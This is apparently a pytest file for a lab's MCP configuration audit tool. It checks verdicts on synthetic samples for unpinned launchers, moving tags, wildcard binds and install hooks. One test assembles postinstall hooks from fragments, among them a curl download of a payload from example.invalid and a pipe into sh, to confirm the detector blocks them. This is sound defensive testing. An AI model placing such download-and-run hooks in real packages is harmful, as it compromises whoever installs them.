"""Expected verdicts for the six synthetic samples in ../samples/.

The samples are inert JSON. Nothing here executes sample content; the
audit under test only parses it.
"""

import importlib.util
import json
from pathlib import Path

LAB = Path(__file__).resolve().parents[1]
SAMPLES = LAB / "samples"

spec = importlib.util.spec_from_file_location(
    "mcp_config_audit", LAB / "detect" / "mcp-config-audit.py")
audit_mod = importlib.util.module_from_spec(spec)
spec.loader.exec_module(audit_mod)


def run(name):
    verdict, findings = audit_mod.audit(SAMPLES / name)
    return verdict, {rule for _, rule, _ in findings}


def test_wildcard_bind_blocks():
    verdict, rules = run("mcp-wildcard-bind.json")
    assert verdict == "BLOCK"
    assert "MCP-WILDCARD-BIND-UNAUTH" in rules


def test_unpinned_launcher_blocks():
    verdict, rules = run("mcp-unpinned-launcher.json")
    assert verdict == "BLOCK"
    assert "MCP-UNPINNED-LAUNCHER" in rules


def test_latest_tag_blocks_as_moving_tag():
    verdict, rules = run("mcp-latest-tag.json")
    assert verdict == "BLOCK"
    assert "MCP-MOVING-TAG" in rules


def test_args_first_order_still_blocks():
    # Key order must not hide the launcher from a structural parse,
    # and the ordering itself is reported for scanner-coverage notes.
    verdict, rules = run("mcp-args-first.json")
    assert verdict == "BLOCK"
    assert "MCP-UNPINNED-LAUNCHER" in rules
    assert "MCP-ARGS-FIRST-ORDER" in rules


def test_pinned_clean_passes():
    verdict, rules = run("mcp-pinned-clean.json")
    assert verdict == "PASS"
    assert rules == set()


def test_dropper_placeholder_warns_for_review():
    # The placeholder hook carries no download/exec signal, so it must
    # not BLOCK -- but an install hook always earns a manual read.
    verdict, rules = run("mcp-dropper-placeholder.json")
    assert verdict == "WARN"
    assert "MCP-INSTALL-HOOK-REVIEW" in rules
    assert "MCP-INSTALL-HOOK-SIGNAL" not in rules


def test_hook_signal_classes_block(tmp_path):
    # Build the risky shape in memory (fragments only, no runnable
    # literal) and confirm each signal class blocks on its own.
    tool = "cu" + "rl"
    cases = {
        "download-tool name": f"{tool} -o payload.bin https://example.invalid/p",
        "remote URL": "node fetch.js https://example.invalid/p",
        "pipe-into-shell shape": "cat payload | " + "sh",
    }
    for label, hook in cases.items():
        manifest = tmp_path / "package.json"
        manifest.write_text(json.dumps(
            {"name": "x", "scripts": {"postinstall": hook}}))
        verdict, findings = audit_mod.audit(manifest)
        assert verdict == "BLOCK", label
        assert any(rule == "MCP-INSTALL-HOOK-SIGNAL"
                   for _, rule, _ in findings), label


def test_pin_state_variants():
    assert audit_mod.pin_state("pkg@1.15.0") == "pinned"
    assert audit_mod.pin_state("@scope/pkg@2.0.1") == "pinned"
    assert audit_mod.pin_state("pkg==0.9.3") == "pinned"
    assert audit_mod.pin_state("pkg@latest") == "moving-tag"
    assert audit_mod.pin_state("pkg@next") == "moving-tag"
    assert audit_mod.pin_state("pkg") == "unpinned"
    assert audit_mod.pin_state("@scope/pkg") == "unpinned"
